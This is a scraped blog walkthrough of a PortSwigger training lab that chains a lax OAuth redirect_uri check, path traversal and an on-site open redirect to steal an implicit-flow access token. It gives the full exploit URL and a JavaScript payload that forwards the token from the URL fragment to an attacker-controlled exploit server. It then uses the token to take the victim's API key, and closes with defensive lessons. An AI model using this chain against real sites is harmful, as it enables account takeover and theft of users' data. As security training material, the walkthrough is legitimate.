# Stealing OAuth access tokens via an open redirect (real lab walkthrough)

Source URL: https://medium.com/@youssefmohammed4015/stealing-oauth-access-tokens-via-an-open-redirect-c7ab9d35984c
Author: Youssef Mohammed (Medium), 2024-12-18 (isAccessibleForFree: true)
Scraped: 2026-12-24

---

Walkthrough of the PortSwigger "Stealing OAuth access tokens via an open redirect" lab (implicit flow + redirect_uri path-traversal + on-site open redirect). Directly useful for eval mapping.

## Setup and flow analysis
Log in (wiener:peter). The blog calls GET /me to fetch user info with the access token. Log out and back in, intercept the GET /auth?client_id=... authorization request.

## Finding the vulnerability
Experimenting with /auth?client_id=..., the redirect_uri cannot be changed to an arbitrary domain, BUT appending to the default value is allowed, including a ../ path-traversal sequence. The blog also has an on-site open redirect at /post/next?path=.

## Exploit URL
Combine the implicit-flow OAuth request with the path-traversal + on-site open redirect so the token (returned in the fragment) is forwarded to the exploit server:
  https://oauth-SERVER/auth?client_id=...&redirect_uri=https://LAB/oauth-callback/../post/next?path=https://EXPLOIT/exploit&response_type=token&nonce=...&scope=openid%20profile%20email
The redirect_uri still starts with the registered https://LAB/oauth-callback (so the authorization server accepts it), but the ../ traversal plus the /post/next?path= open redirect forward the response (with the access token in the URL fragment) to the attacker's exploit server. response_type=token means the implicit flow puts the token in the fragment.

## Token extraction on the exploit server
Fragment is not sent in the normal navigation, so a script on the exploit page copies location.hash into a query string so it reaches the exploit server access log:
  <script>window.location = '/?'+document.location.hash.substr(1)</script>
Refined to drive the victim through the whole flow:
  <script>
  if(!document.location.hash){ window.location='https://oauth-SERVER/auth?client_id=...&redirect_uri=https://LAB/oauth-callback/../post/next?path=https://EXPLOIT/exploit/&response_type=token&nonce=...&scope=openid%20profile%20email' }
  else { window.location='/?'+document.location.hash.substr(1) }
  </script>
Store, deliver to victim, read the stolen token from the access log.

## Impact
Put the stolen access token in the Authorization header of GET /me to fetch the victim's data including their API key; submit the API key to solve.

## Lessons
Strict redirect_uri validation (exact match, no appending/traversal); on-site open redirects become critical when chained with OAuth; the implicit flow leaks the token in the fragment, so careful token handling matters. This is the canonical chain: lax-redirect_uri (append/traversal) + on-site open redirect + implicit-flow fragment token = token theft and ATO.
